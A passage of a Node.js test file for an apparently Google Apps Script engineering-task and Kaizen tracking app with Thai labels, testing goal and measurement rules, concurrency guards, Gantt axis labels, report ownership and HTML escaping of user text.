    assert.strictEqual(goalRows(id).find((x) => x["รอบ"] === 2)["เป้า"], 9);
    today("2027-06-03"); M(id, "2027-04", 11); M(id, "2027-05", 15);
    const snapPb = Q.g.kzBoard_("2027-06-03");
    assert.strictEqual(snapPb[id].ev.proposal.kind, "pullback");
    A(id, "pullback", "confirm");
    const reviews = () => board().tasks.filter((t) => /^ทบทวนวิธีปรับปรุง/.test(t["ชื่องาน"]) && t["รหัสโปรเจค"] === id).length;
    assert.strictEqual(reviews(), 1);
    assert.throws(() => stale(snapPb, () => A(id, "pullback", "confirm")), /ไม่เป็นปัจจุบันแล้ว/, "ดึงกลับซ้ำจากหน้าจอเก่า");
    assert.strictEqual(reviews(), 1, "ไม่มีงานทบทวนที่สอง");
    // บันทึกผลเดือนเดียวกันพร้อมกัน (ทั้งสองคิดว่ายังไม่มีแถว) → ห้ามมีแถวซ้ำ
    const idM = mkProj();
    today("2027-02-03");
    const realRd = Q.g.rdRead_;
    let first = true;
    Q.g.rdRead_ = (name) => { const rows = realRd(name); if (name === "ENG-ผลวัด" && first) { first = false; return rows; } return rows; };
    M(idM, "2026-11", 9);
    Q.g.rdRead_ = realRd;
    const dupRows = () => board().meas.filter((x) => x["รหัสโปรเจค"] === idM && x["เดือน"] === "2026-11").length;
    assert.strictEqual(dupRows(), 1);
    Q.g.rdSheet_("ENG-ผลวัด", Q.g.ENGMEAS_HEAD);
    const realExists = Q.g.rdRead_;
    Q.g.rdRead_ = (name) => (name === "ENG-ผลวัด" ? [] : realExists(name));     // ผู้เรียกคนที่สองมองไม่เห็นแถวที่เพิ่งเขียน
    assert.throws(() => M(idM, "2026-11", 8), /พร้อมกัน|ซ้ำ/, "แถวผลวัดเดือนเดิมซ้ำถูกกั้น");
    Q.g.rdRead_ = realExists;
    assert.strictEqual(dupRows(), 1, "ยังเหลือแถวเดียว");

    // — ลำดับที่ล้มได้: ขั้นรองล้มต้องไม่ทำให้โปรเจคค้าง —
    const idF = mkProj();
    today("2027-02-03"); M(idF, "2026-11", 9); M(idF, "2026-12", 9); M(idF, "2027-01", 8);
    const realSet = Q.g.engProjSetStatus_;
    Q.g.engProjSetStatus_ = () => { throw new Error("ล็อกหมดเวลา"); };
    A(idF, "close", "confirm");                                            // ตั้งสถานะโปรเจคล้ม แต่ต้องไม่ทำให้ข้อเสนอค้าง
    Q.g.engProjSetStatus_ = realSet;
    assert.strictEqual(goalRows(idF)[0]["ระยะ"], "ติดตามผล", "รอบปิดแล้วแม้ขั้นตั้งสถานะล้ม");
    assert.ok(logsOf(idF).some((x) => /ตั้งสถานะโปรเจคเป็นเสร็จไม่สำเร็จ/.test(x["ข้อความ"])), "บอกผู้ใช้ให้แก้สถานะเอง");
    const realSetGoal = Q.g.kzSetGoal_;
    Q.g.kzSetGoal_ = (g, set, who) => { if (set["ระยะ"] === "จบรอบ") throw new Error("ล็อกหมดเวลา"); return realSetGoal(g, set, who); };
    A(idF, "raise", "confirm", { target: 9 });                              // ปิดแถวรอบเก่าล้ม แต่รอบใหม่ต้องถูกสร้างและใช้ได้
    Q.g.kzSetGoal_ = realSetGoal;
    assert.strictEqual(board().kz[idF].goal["รอบ"], 2, "รอบ 2 เป็นรอบปัจจุบัน");
    assert.strictEqual(board().kz[idF].state, "กำลังปรับปรุง");
    today("2027-06-03"); M(idF, "2027-04", 11); M(idF, "2027-05", 15);
    const realTask = Q.g.engSaveTask_;
    Q.g.engSaveTask_ = () => { throw new Error("เครื่องจักรไม่พบ"); };
    A(idF, "pullback", "confirm");                                          // สร้างงานทบทวนล้ม แต่ระยะต้องเป็นทบทวนแล้ว
    Q.g.engSaveTask_ = realTask;
    assert.strictEqual(board().kz[idF].goal["ระยะ"], "ทบทวน");
    assert.ok(logsOf(idF).some((x) => /สร้างงานทบทวนไม่สำเร็จ/.test(x["ข้อความ"])));
    assert.throws(() => A(idF, "pullback", "confirm"), /ไม่เป็นปัจจุบันแล้ว/, "ลองซ้ำไม่สร้างงานทบทวนซ้ำ");

    // — เป้าห้ามผ่อนเงียบ ๆ: มีผลวัดแล้ว/รอบ ≥ 2 วิศวกรทำให้เข้มขึ้นได้อย่างเดียว ผู้จัดการผ่อนได้ (ลงไทม์ไลน์) · ค่าก่อนทำแก้ไม่ได้เมื่อมีผลวัด —
    const G = (project, extra) => Object.assign({ project, metric: "Downtime", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 }, extra);
    const id3 = mkProj();
    today("2026-12-03"); M(id3, "2026-11", 9);
    assert.throws(() => Q.g.apiEngSaveGoal("eng1", G(id3, { target: 15 })), /เข้มขึ้นได้เท่านั้น/, "มีผลวัดแล้ว ผ่อนเป้าไม่ได้");
    assert.throws(() => Q.g.apiEngSaveGoal("eng1", G(id3, { baseline: 20 })), /ค่าก่อนทำแก้ไม่ได้/, "มีผลวัดแล้ว แก้ค่าก่อนทำไม่ได้");
    assert.strictEqual(J(Q.g.apiEngSaveGoal("eng1", G(id3, { target: 9 })))["เป้า"], 9, "เข้มขึ้นได้");
    assert.strictEqual(J(Q.g.apiEngSaveGoal("lead", G(id3, { target: 12 })))["เป้า"], 12, "ผู้จัดการผ่อนได้");
    assert.ok(logsOf(id3).some((x) => x["ชนิด"] === "แก้เป้า" && /เป้า: 9 → 12/.test(x["ข้อความ"]) && x["ผู้บันทึก"] === "ผู้จัดการ"), "การผ่อนเป้าลงไทม์ไลน์พร้อมชื่อผู้แก้");
    assert.throws(() => Q.g.apiEngSaveGoal("eng1", G(id, { target: 15 })), /เข้มขึ้นได้เท่านั้น/, "รอบ 2 ผ่อนเป้าไม่ได้ (รอบ 2 เป้า 9 → 15)");
    // ยังไม่มีผลวัดและเป็นรอบ 1: แก้ได้อิสระ
    const id4 = mkProj();
    assert.strictEqual(J(Q.g.apiEngSaveGoal("eng1", G(id4, { target: 14, baseline: 20 })))["เป้า"], 14, "ยังไม่มีผลวัด รอบ 1 แก้เป้าได้");

    // — เจ้าของโปรเจคไม่ได้ใช้งานแล้ว: ดึงกลับต้องไม่ติด งานทบทวนตกกับผู้ที่กดยืนยัน —
    const idO = J(Q.g.apiEngSaveProject("lead", P({ name: "เจ้าของลาออก", owner: "วิศวกรสอง", status: "กำลังทำ", machine: "UV 1" })))["รหัสโปรเจค"];
    today("2026-10-21");
    Q.g.apiEngSaveGoal("lead", { project: idO, metric: "Downtime", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 });
    today("2027-02-03"); M(idO, "2026-11", 9, "lead"); M(idO, "2026-12", 9, "lead"); M(idO, "2027-01", 8, "lead");
    A(idO, "close", "confirm", {}, "lead"); A(idO, "raise", "confirm", { target: 9 }, "lead");
    today("2027-06-03"); M(idO, "2027-04", 11, "lead"); M(idO, "2027-05", 15, "lead");
    const realTeam = Q.g.team_;
    Q.g.team_ = () => realTeam().filter((m) => m.name !== "วิศวกรสอง");
    A(idO, "pullback", "confirm", {}, "lead");
    Q.g.team_ = realTeam;
    const rt = board().tasks.find((t) => /^ทบทวนวิธีปรับปรุง/.test(t["ชื่องาน"]) && t["รหัสโปรเจค"] === idO);
    assert.ok(rt && rt["ผู้รับผิดชอบ"] === "ผู้จัดการ" && /ไม่ได้ใช้งานแล้ว/.test(rt["รายละเอียด"]), "งานทบทวนตกกับผู้กดยืนยัน พร้อมหมายเหตุ: " + JSON.stringify(rt));

    // — รายงาน: เครดิต Kaizen หลังปิดโปรเจคต้องปรากฏในปีที่วัด และต้องบอกเจ้าของ (ไม่เครดิตผิดคน) —
    today("2027-12-31");
    const kz27 = J(Q.g.apiEngReportData("eng1", { from: "2027-01-01", to: "2027-12-31" })).kaizen;
    const row = kz27.find((k) => k.id === id);
    assert.ok(row && row.owner === "วิศวกรหนึ่ง" && row.own === true && row.rounds === 2, "โปรเจคที่ปิดไปแล้วแต่ยังมีผลวัด/รอบใหม่ในปี 2027 ต้องอยู่ในรายงานปี 2027: " + JSON.stringify(kz27.map((k) => k.id)));
    Q.g.apiEngSaveTask("lead", T({ name: "งานของคนสอง", owner: "วิศวกรสอง", project: id, machine: "" }));
    const other = J(Q.g.apiEngReportData("eng2", { from: "2027-01-01", to: "2027-12-31" })).kaizen.find((k) => k.id === id);
    assert.ok(other && other.own === false && other.owner === "วิศวกรหนึ่ง", "โปรเจคของคนอื่นที่เรามีแค่งานย่อย: มีเครื่องหมายและชื่อเจ้าของ");
    Q.g.apiEngReportPdf("eng2", { from: "2027-01-01", to: "2027-12-31" });
    assert.ok(/โปรเจคของผู้อื่น/.test(Q.__html) && /วิศวกรหนึ่ง/.test(Q.__html), "PDF ระบุเจ้าของโปรเจค Kaizen ที่ไม่ใช่ของผู้ออกรายงาน");
  }

  // ไม่มีทางลบงาน
  const srv = code.slice(code.indexOf("function engLevel_("), code.indexOf("function notifyNewTicket_(t)"));
  assert.ok(!/deleteRow|clearContent|apiEngDelete/.test(srv), "ต้องไม่มีทางลบแถวงานวิศวกร");

  // หน้าเว็บ
  assert.ok(/class="tab-btn hidden" id="navEng" data-tab="eng"/.test(idx) && /id="tab-eng" class="tab-panel hidden/.test(idx), "เมนู/แผงงานวิศวกร ซ่อมเป็นค่าเริ่มต้น");
  assert.ok(/NEED_LOGIN = \[[^\]]*"eng"/.test(app) && /eng: \["งานวิศวกร"/.test(app) && app.includes('if (name === "eng") openEngTab();'));
  const ej = app.slice(app.indexOf("const ENG_DONE ="), app.indexOf("async function init() {"));
  assert.ok(/isMgr\(\) \|\| ME\.role === "LEAD" \? "manager" : ME\.role === "ENG" \? "engineer"/.test(ej) && /!ME \|\| TV_URL \|\| ISO\.restricted \? ""/.test(ej), "เมนูโผล่เฉพาะ ENG/LEAD/ADMIN ไม่ใช่โหมดทีวี และไม่ใช่บัญชี DCC");
  assert.ok(/ENG\.data = null; closeEngForm\(\); engNav\(\);/.test(app) && /adminNav\(\);\s*engNav\(\);/.test(app) && /initAdmin\(\);\s*initEng\(\);/.test(app), "เปลี่ยนคน/กู้ตัวตนแล้วคำนวณเมนูใหม่ และผูกอีเวนต์");
  assert.ok(/gsAuth\(proj \? "apiEngSaveProject" : "apiEngSaveTask", p\)/.test(ej) && /ganttHtml\(rows, today\)/.test(ej) && /ganttHtml\(\[engProjBar\(p\)\]\.concat\(ts\.map\(engTaskBar\)\), ENG\.data\.today\)/.test(ej) && /ganttHtml\(list\.map\(engProjBar\)/.test(ej), "ไทม์ไลน์ทุกแบบใช้ ganttHtml ตัวเดิมของ R&D");
  assert.ok(/id="engModal" class="hidden fixed inset-0/.test(idx) && /id="engModalX"/.test(idx) && /id="engForm"/.test(idx) && /!\$\("#engModal"\)\.classList\.contains\("hidden"\)\) engTryClose\(\)/.test(app), "ฟอร์มงานวิศวกรเป็นหน้าต่างเด้งแบบเดียวกับ R&D และกด Esc ปิดได้");
  assert.ok(app.indexOf("\n  on(\"") > app.indexOf("function initEng()"), "ตัวช่วย on() มีเฉพาะใน initEng — ที่อื่นเรียกแล้ว init ล้ม");
  assert.ok(/gsAuth\("apiEngReportPdf", o\)/.test(ej) && /gsAuth\("apiEngReportData", o\)/.test(ej) && /savePdfBlob\(res\)/.test(ej) && /ensureXlsx\(\)/.test(ej) && /XLSX\.writeFile\(/.test(ej) && /id="engRep"/.test(ej), "ปุ่มออกรายงาน PDF/Excel ใช้ตัวเดิม (savePdfBlob, ensureXlsx)");
  assert.ok(/gsAuth\("apiEngSetStatus", id, to, pct\)/.test(ej) && /data-engqs/.test(ej) && /!e\.target\.closest\("select"\)/.test(ej) && /e\.target\.dataset\.engqs\) engQuickLater/.test(ej) && /setTimeout\(\(\) => engQuick\(sel\), 700\)/.test(ej) && /label: "ย้อนกลับ"/.test(ej) && /\.focus\(\);\s*toast\(/.test(ej), "สถานะด่วน: หน่วง 0.7 วิ · ย้อนกลับได้ · คืนโฟกัส");
  assert.ok(/table class="w-full text-sm as-cards"><thead><tr class="th-row">\$\{\["รหัส", "งาน", "โปรเจค", "ผู้รับผิดชอบ", "ความสำคัญ"/.test(ej) && !/adm-utbl/.test(ej.slice(ej.indexOf("function engTableHtml"), ej.indexOf("function engBar"))), "ตาราง งานทั้งหมด เป็นการ์ดบนมือถือ (as-cards) ไม่ใช่ตารางกว้าง");
  assert.ok(/function toast\(msg, ok = true, action\)/.test(app) && /toast-act/.test(fs.readFileSync("gas/styles.html", "utf8")), "toast มีปุ่มการกระทำ");
  assert.ok(/const engOwnerInput = /.test(ej) && /engOwnerInput\("engFOwner"/.test(ej) && /engOwnerInput\("engPOwner"/.test(ej) && /list="engPeople"/.test(ej) && /id="engRName"/.test(ej) && /id="engRPos"/.test(ej) && /name: g\("engRName"\)\.value, position: g\("engRPos"\)\.value/.test(ej), "ช่องชื่อวิศวกร: ฟอร์มงาน/โปรเจค (พิมพ์+รายการแนะนำ) และรายงาน (ชื่อ+ตำแหน่ง)");
  assert.ok(!/<select id="engFOwner"|<select id="engPOwner"/.test(ej), "ผู้รับผิดชอบไม่ใช่ดรอปดาวน์ปิดตายแล้ว");
  assert.ok(/Noto\+Sans\+Thai\+Looped/.test(fs.readFileSync("gas/index.html", "utf8")) && /font-family: 'Noto Sans Thai Looped'/.test(fs.readFileSync("gas/styles.html", "utf8")) && !/Sarabun/.test(fs.readFileSync("gas/app.html", "utf8")), "ฟอนต์เว็บเป็น Noto Sans Thai Looped ทั้งหน้าและ canvas/Chart (PDF ไม่แตะ)");
  assert.ok(/function engTryClose\(\)/.test(ej) && /ENG\.dirty && !ENG\.warned/.test(ej) && /addEventListener\("click", engTryClose\)/.test(ej) && /id === "engCancel"\) \{ engTryClose\(\)/.test(ej) && /ปิดโดยไม่บันทึก/.test(ej) && !/>\$\{can \? "ยกเลิก" : "ปิด"\}</.test(ej), "ปิดฟอร์ม: เตือนก่อนทิ้ง · ปุ่มไม่ใช้คำว่า ยกเลิก ซ้ำกับสถานะ");
  assert.ok(/id="engFReasonWrap" class="sm:col-span-2 hidden"/.test(ej) && /id="engPReasonWrap" class="sm:col-span-2 hidden"/.test(ej) && /function engStatusChanged\(sel\)/.test(ej) && /\$\("#engFPct"\)\.value = 100/.test(ej) && (ej.match(/engSec\(/g) || []).length >= 6, "เหตุผลยกเลิกซ่อนไว้จนเลือกสถานะนั้น · เสร็จ=100% · ฟอร์มแบ่งกลุ่ม");
  assert.ok(/apiEngReportPreview/.test(ej) && /id="engRSum"/.test(ej) && /id="engRStatus"/.test(ej) && /seq === ENG\._rseq/.test(ej) && /type="hidden" id="engRWho"/.test(ej), "รายงาน: สรุปสด (ทิ้งคำตอบเก่า) · บรรทัดสถานะแยกจากข้อผิดพลาด · วิศวกรไม่เห็นช่องเลือกคน");
  assert.ok(/head: last \+ " · "/.test(ej) && /· รอ " \+ t\["รอหลังจากงาน"\]/.test(ej) && /· เลย " \+ engLateDays\(t\)/.test(ej), "ไทม์ไลน์ตามคนมีหัวกลุ่ม · ป้ายแถบบอกรอ/เลยกำหนดเป็นข้อความ");
  // คลาสที่ใช้ในมาร์กอัปงานวิศวกรต้องมีนิยามจริง — ชุด Tailwind ที่ฝังถูกตัดเหลือเท่าที่ใช้ (เคยพลาด w-11/h-11/gap-x-4/justify-end แล้วขนาดปุ่ม/การจัดวางเพี้ยนเงียบ ๆ)
  {
    const css = fs.readFileSync("gas/styles.html", "utf8") + fs.readFileSync("gas/tw.html", "utf8");
    const mk0 = idx.indexOf('id="engModal"'), tb0 = idx.indexOf('id="tab-eng"');
    const toks = new Set();
    for (const m of (ej + idx.slice(mk0, mk0 + 900) + idx.slice(tb0, tb0 + 1200)).matchAll(/class="([^"${}`]*)"/g)) m[1].split(/\s+/).filter(Boolean).forEach((t) => toks.add(t));
    const esc2 = (t) => t.replace(/([:/\[\]!.%])/g, "\\$1");
    const missing = [...toks].filter((t) => { const bare = t.replace(/^(sm|md|lg|hover|focus):/, ""); return !["th-row"].includes(t) && ![t, bare].some((x) => css.includes("." + x) || css.includes("." + esc2(x))); });
    assert.deepStrictEqual(missing, [], "คลาสที่ไม่มีนิยามในสไตล์ใด ๆ: " + missing.join(" "));
  }
  assert.ok(/function engGoalFormHtml\(\)/.test(ej) && /function engMeasFormHtml\(\)/.test(ej) && /gsAuth\("apiEngSaveGoal", /.test(ej) && /gsAuth\("apiEngSaveMeasure", /.test(ej) && /kzSuggest\(/.test(ej) && /data-enggoal/.test(ej) && /data-engmeas/.test(ej) && /kind === "goal"/.test(ej) && /kind === "meas"/.test(ej) && /id === "engMUse"/.test(ej), "ฟอร์มตั้งเป้า/บันทึกผลวัดต่อเข้ากับหน้าต่างเด้งเดิม");
  assert.ok(/data-engview="kz"/.test(idx) && /id="navEngCount" class="nav-pill zero"/.test(idx) && /function engKzClick\(/.test(ej) && /gsAuth\("apiEngKzAct", p\)/.test(ej) && /data-kzreload/.test(ej) && /engNavBadge\(\)/.test(ej) && /v === "kz"/.test(ej) && /id === "engKzF"|engKzF/.test(ej), "แท็บ ติดตาม Kaizen + ป้ายนับที่เมนู + ยืนยันผ่าน apiEngKzAct");
  assert.ok(/if \(d\.kaizen\.length\) add\("Kaizen", /.test(ej) && /"ก่อนทำ", "ล่าสุด", "เดือนล่าสุด", "เป้า"/.test(ej), "Excel มีแผ่น Kaizen จากข้อมูลชุดเดียวกับ PDF");
  assert.ok(/data-engview="proj"/.test(idx) && /data-engview="list"/.test(idx) && /data-engview="gantt"/.test(idx), "แท็บ โปรเจค / งานทั้งหมด / ไทม์ไลน์ตามคน");
  assert.ok(/function paintEngList\(\)/.test(ej) && /paintEngList\(\);\s*const q = \$\("#engQ"\)/.test(ej), "ค้นหาไม่สร้างฟอร์มที่กำลังกรอกใหม่");
  assert.ok(!/delete|data-engdel/i.test(ej.replace(/ไม่มีลบ/g, "")), "ไม่มีปุ่มลบงาน");
  assert.ok(!/(^|[^:"'`])\/\/[^\n]*/.test(ej.replace(/\/\*[\s\S]*?\*\//g, "").replace(/`[^`]*`/g, "").replace(/"[^"\n]*"/g, "")), "ไม่มีสแลชคู่ที่ HtmlService จะตัดทิ้ง");
  // ข้อความจากผู้ใช้ผ่าน esc() ก่อนลง HTML
  const raw = ej.match(/\$\{[^}]*\["(ชื่องาน|ชื่อโปรเจค|รหัสโปรเจค|รหัสงาน|ผู้รับผิดชอบ|เครื่องจักร|ข้อความ|ผู้บันทึก|รายละเอียด|ใบแจ้งซ่อมที่เกี่ยวข้อง|รอหลังจากงาน)"\][^}]*\}/g) || [];
  assert.ok(raw.length > 5 && raw.every((x) => /esc\(|v\("|\.join\(|=== o|\? " selected"|engCanEdit|ME\.name|engAfterOpts\(|engRoNote\(/.test(x)), "ข้อความผู้ใช้ต้องผ่าน esc(): " + raw.filter((x) => !/esc\(|v\("|\.join\(|=== o|\? " selected"|engCanEdit|ME\.name|engAfterOpts\(|engRoNote\(/.test(x)).join(" | "));
}

/* ═══ Gantt: แกนเวลาปรับความละเอียดตามความยาวช่วง (สั้น = วัน · กลาง = สัปดาห์ชิดวันจันทร์ · ยาว = เดือน) เดิมช่วงสั้นแกนว่างเพราะไม่มีวันที่ 1 ของเดือน ═══ */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const src = app.slice(app.indexOf("function ganttLayout("), app.indexOf("function recipeCalc(")) + app.slice(app.indexOf("function ganttHtml("), app.indexOf("function rdProgress("));
  const g = {};
  vm.runInNewContext("const esc = (s) => String(s); const tt = (a) => a; const MONTHS = () => ['ม.ค.','ก.พ.','มี.ค.','เม.ย.','พ.ค.','มิ.ย.','ก.ค.','ส.ค.','ก.ย.','ต.ค.','พ.ย.','ธ.ค.'];" + src + ";this.ganttHtml = ganttHtml; this.ganttLayout = ganttLayout;", g);
  const labels = (h) => [...h.matchAll(/class="g-m[^"]*" style="left:[\d.]+%">([^<]*)</g)].map((x) => x[1]);
  const G = (s, d, today) => g.ganttHtml([{ id: "a", label: "a", start: s, due: d, cls: "g-plan" }], today || s);
  const short = labels(G("2026-10-22", "2026-10-29"));
  assert.ok(short.length >= 3 && short.length <= 8, "ช่วงสั้นมีป้ายวันที่ " + short.join("|"));
  assert.ok(/^19 ต\.ค\. 2026$/.test(short[0]) && short.slice(1).every((x) => /^\d+( [^ ]+)?$/.test(x)), "ป้ายแรกมีเดือน+ปี ที่เหลือเป็นวันที่ " + short.join("|"));
  const cross = labels(G("2026-10-25", "2026-11-08"));
  assert.ok(cross.some((x) => /พ\.ย\./.test(x)), "ข้ามเดือนต้องมีชื่อเดือนใหม่ " + cross.join("|"));
  // ช่วงกลาง (~90 วัน): ทุกป้ายหลังป้ายแรกเป็นวันจันทร์ และห่างกัน 7 หรือ 14 วัน
  const mid = G("2026-09-01", "2026-11-30"), midHtml = [...mid.matchAll(/class="g-m[^"]*" style="left:([\d.]+)%"/g)].map((x) => +x[1]);
  assert.ok(labels(mid).length >= 3 && labels(mid).length <= 8, "ช่วงกลางไม่เกิน 8 ป้าย " + labels(mid).join("|"));
  const span = g.ganttLayout([{ id: "a", start: "2026-09-01", due: "2026-11-30" }], { today: "2026-09-01" }).days;
  const gaps = midHtml.slice(1).map((v, i) => Math.round((v - midHtml[i]) * span / 100));
  assert.ok(gaps.every((x) => x === gaps[0]) && [7, 14].includes(gaps[0]), "ช่วงกลางป้ายห่างเท่ากัน 7/14 วัน " + gaps.join(","));
  assert.ok(/class="g-m g-y" style="left:[\d.]+%">\d+ [^ ]+ 2026</.test(mid), "ป้ายแรกมีปี");
  const first = midHtml[0] * span / 100;
  assert.ok(new Date(Date.UTC(2026, 7, 29) + Math.round(first) * 864e5).getUTCDay() === 1 || midHtml.length < 2, "ป้ายสัปดาห์ชิดวันจันทร์");
  // คำอธิบายสีใต้ทุก Gantt (เฉพาะสถานะที่มีในกราฟ) · แถวหัวกลุ่มไม่ถูกนับเป็นแถวที่ไม่มีวันที่ · แถบมี aria-label
  const mixed = g.ganttHtml([{ head: "วิศวกรหนึ่ง · 2 งาน" }, { id: "a", label: "งาน A", start: "2026-10-22", due: "2026-10-29", cls: "g-doing", pct: 40 }, { id: "b", label: "งาน B", start: "", due: "", cls: "g-block" }], "2026-10-22");
  assert.ok(/class="g-legend"/.test(mixed) && />กำลังทำ</.test(mixed) && !/>เลยกำหนด</.test(mixed) && !/>เสร็จ</.test(mixed) && /ติดขัด\/รอผู้อื่น\/พักไว้ \(กรอบเส้นประ\)/.test(mixed) && /วันนี้<\/span><\/p>/.test(mixed), "คำอธิบายสีแสดงเฉพาะสถานะที่มีในกราฟ");
  assert.ok(/class="g-row g-head"><div class="g-label" title="วิศวกรหนึ่ง · 2 งาน">/.test(mixed) && /1 แถวไม่มีวันที่/.test(mixed), "แถวหัวกลุ่มแสดงและไม่ถูกนับเป็นแถวไม่มีวันที่ (นับ 1 แถวจากงาน B)");
  assert.ok(/role="img" aria-label="งาน A: 2026-10-22 → 2026-10-29, 40%"/.test(mixed), "แถบ Gantt มี aria-label บอกวันที่และความคืบหน้า");
  const noHead = g.ganttHtml([{ id: "a", label: "A", start: "2026-10-22", due: "2026-10-29", cls: "g-done", pct: 100 }], "2026-10-22");
  assert.ok(!/g-head/.test(noHead) && />เสร็จ</.test(noHead));
  const long = labels(G("2025-03-01", "2026-09-01", "2026-05-01"));
  assert.ok(long.length > 3 && long.every((x) => !/^\d+$/.test(x)), "ช่วงยาวยังเป็นป้ายเดือน " + long.join("|"));
}

/* ═══ Kaizen engine: เครื่องยนต์กติกาวงจร PDCA (ฟังก์ชันบริสุทธิ์) ═══ */
{
  const kz = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), kz);
  const J = (o) => JSON.parse(JSON.stringify(o));
  const BASE = { "ระยะ": "กำลังปรับปรุง", "เริ่มวัดเดือน": "2026-01", "ถึงเป้าเดือน": "", "นับตั้งแต่เดือน": "", "เลิกเสนอถึงเดือน": "" };
  const E = (g, meas, today, active = true) => J(kz.kzEvaluate_(Object.assign({}, BASE, g), meas.map(([m, ok]) => ({ "เดือน": m, "ผ่าน": ok })), today || "2026-12-31", 5, active));
  const P = (g, meas, today) => E(g, meas, today).proposal;
  const FOLLOW = { "ระยะ": "ติดตามผล", "ถึงเป้าเดือน": "2026-02", "นับตั้งแต่เดือน": "2026-02" };

  assert.strictEqual(kz.kzMonthAdd_("2026-12", 1), "2027-01");
  assert.strictEqual(kz.kzMonthAdd_("2026-01", -1), "2025-12");
  assert.strictEqual(kz.kzMonthAdd_("2026-03", 0), "2026-03");
  assert.deepStrictEqual([kz.kzPass_("ลด", 10, 10), kz.kzPass_("ลด", 10.1, 10), kz.kzPass_("เพิ่ม", 90, 90), kz.kzPass_("เพิ่ม", 89.9, 90)], [true, false, true, false], "ลด ≤ เป้า · เพิ่ม ≥ เป้า");

  // ค้างวัด: เลยวันที่ 5 ของเดือนถัดไป
  let r = E({}, [], "2026-02-05");
  assert.deepStrictEqual([r.missing, r.overdue], [["2026-01"], false], "วันที่ 5 ยังไม่เกินกำหนด");
  assert.strictEqual(E({}, [], "2026-02-06").overdue, true, "วันที่ 6 ค้างวัด");
  r = E({}, [], "2026-01-20");
  assert.deepStrictEqual([r.missing, r.overdue, r.nextDue], [[], false, "2026-01"], "เดือนปัจจุบันยังไม่ถึงกำหนด");
  r = E({}, [["2026-01", true]], "2026-03-20");
  assert.deepStrictEqual([r.missing, r.nextDue], [["2026-02"], "2026-02"], "วัดแล้วไม่ค้าง");
  // โปรเจควางแผน/ยกเลิก (active=false): ไม่ค้าง ไม่เสนอ
  r = E({}, [["2026-01", true]], "2026-06-30", false);
  assert.deepStrictEqual([r.missing, r.overdue, r.proposal], [[], false, null]);

  // กำลังปรับปรุง: ผ่านครั้งแรก = เสนอปิด
  assert.deepStrictEqual(J(P({}, [["2026-01", false], ["2026-02", true]])), { kind: "close", month: "2026-02", reason: P({}, [["2026-01", false], ["2026-02", true]]).reason });
  assert.strictEqual(P({}, [["2026-01", false], ["2026-02", false]]), null);
  assert.strictEqual(P({}, []), null);

  // นิ่ง 3 เดือนติด (นับรวมเดือนที่จบ) → เสนอเป้าใหม่
  assert.deepStrictEqual([P(FOLLOW, [["2026-02", true], ["2026-03", true], ["2026-04", true]]).kind, P(FOLLOW, [["2026-02", true], ["2026-03", true], ["2026-04", true]]).month], ["raise", "2026-04"]);
  assert.strictEqual(P(FOLLOW, [["2026-02", true], ["2026-03", true]]), null, "แค่ 2 เดือนยังไม่พอ");
  // ข้ามปี
  const FY = { "ระยะ": "ติดตามผล", "ถึงเป้าเดือน": "2026-11", "นับตั้งแต่เดือน": "2026-11" };
  assert.deepStrictEqual([P(FY, [["2026-11", true], ["2026-12", true], ["2027-01", true]]).kind, P(FY, [["2026-11", true], ["2026-12", true], ["2027-01", true]]).month], ["raise", "2027-01"], "ธ.ค.→ม.ค. ต่อเนื่อง");
  // เดือนขาดตัดสาย
  assert.strictEqual(P(Object.assign({}, FOLLOW), [["2026-02", true], ["2026-04", true], ["2026-05", true]]), null, "ขาดเดือน 03 ไม่ใช่ 3 เดือนติด");
  assert.ok(E(Object.assign({}, FOLLOW, { "เริ่มวัดเดือน": "2026-02" }), [["2026-02", true], ["2026-04", true], ["2026-05", true]], "2026-07-20").missing.includes("2026-03"), "เดือนที่ขาดอยู่ใน missing");

  // เกินเป้า 2 เดือนติด · แกว่ง 2 ใน 3 · เกินเดือนเดียว
  let p = P(FOLLOW, [["2026-02", true], ["2026-03", false], ["2026-04", false]]);
  assert.ok(p && p.kind === "pullback" && p.month === "2026-04" && /เกินเป้า 2 เดือนติด/.test(p.reason), "เกินติด 2 เดือน");
  p = P(FOLLOW, [["2026-02", false], ["2026-03", true], ["2026-04", false]]);
  assert.ok(p && p.kind === "pullback" && /2 ใน 3/.test(p.reason), "แกว่ง 2 ใน 3");
  assert.strictEqual(P(FOLLOW, [["2026-02", true], ["2026-03", true], ["2026-04", false]]), null, "เกินเดือนเดียว ยังไม่ดึงกลับ");

  // ทบทวน → กลับติดตาม: ผลก่อนขอบ (นับตั้งแต่เดือน) ถูกเมิน
  const REV = { "ระยะ": "ทบทวน", "นับตั้งแต่เดือน": "2026-05" };
  p = P(REV, [["2026-04", true], ["2026-05", true]]);
  assert.ok(p && p.kind === "resume" && p.month === "2026-05");
  assert.strictEqual(P(REV, [["2026-04", true], ["2026-05", false]]), null, "ผลก่อนขอบไม่นับ และเดือนหลังขอบไม่ผ่าน");
  // หลัง resume: นับเฉพาะเดือน ≥ ขอบ → ไม่ดึงกลับซ้ำทันที
  assert.strictEqual(P({ "ระยะ": "ติดตามผล", "นับตั้งแต่เดือน": "2026-05", "ถึงเป้าเดือน": "2026-02" }, [["2026-03", false], ["2026-04", false], ["2026-05", true]]), null);

  // ปฏิเสธข้อเสนอ (เลิกเสนอถึงเดือน): ผลใหม่กว่าขอบจึงเสนออีก
  assert.strictEqual(P(Object.assign({}, FOLLOW, { "เลิกเสนอถึงเดือน": "2026-04" }), [["2026-02", true], ["2026-03", true], ["2026-04", true]]), null);
  p = P(Object.assign({}, FOLLOW, { "เลิกเสนอถึงเดือน": "2026-04" }), [["2026-02", true], ["2026-03", true], ["2026-04", true], ["2026-05", true]]);
  assert.ok(p && p.kind === "raise" && p.month === "2026-05");
  // ปฏิเสธข้อเสนอ "ปิด" แล้วผ่านเดือนถัดไป → เสนอด้วยเดือนที่ใหม่กว่า
  p = P({ "เลิกเสนอถึงเดือน": "2026-02" }, [["2026-02", true], ["2026-03", true]]);
  assert.ok(p && p.kind === "close" && p.month === "2026-03");

  // รอบ ≥ 2 ที่ยังปรับปรุง: ผลย้อนแย่เกิน "เป้ารอบก่อน" 2 เดือน (ติด หรือ 2 ใน 3) = ถอยหลัง → เสนอดึงกลับ · ยังไม่ถึงเป้าใหม่แต่ไม่เกินเป้าเดิม = ปกติ
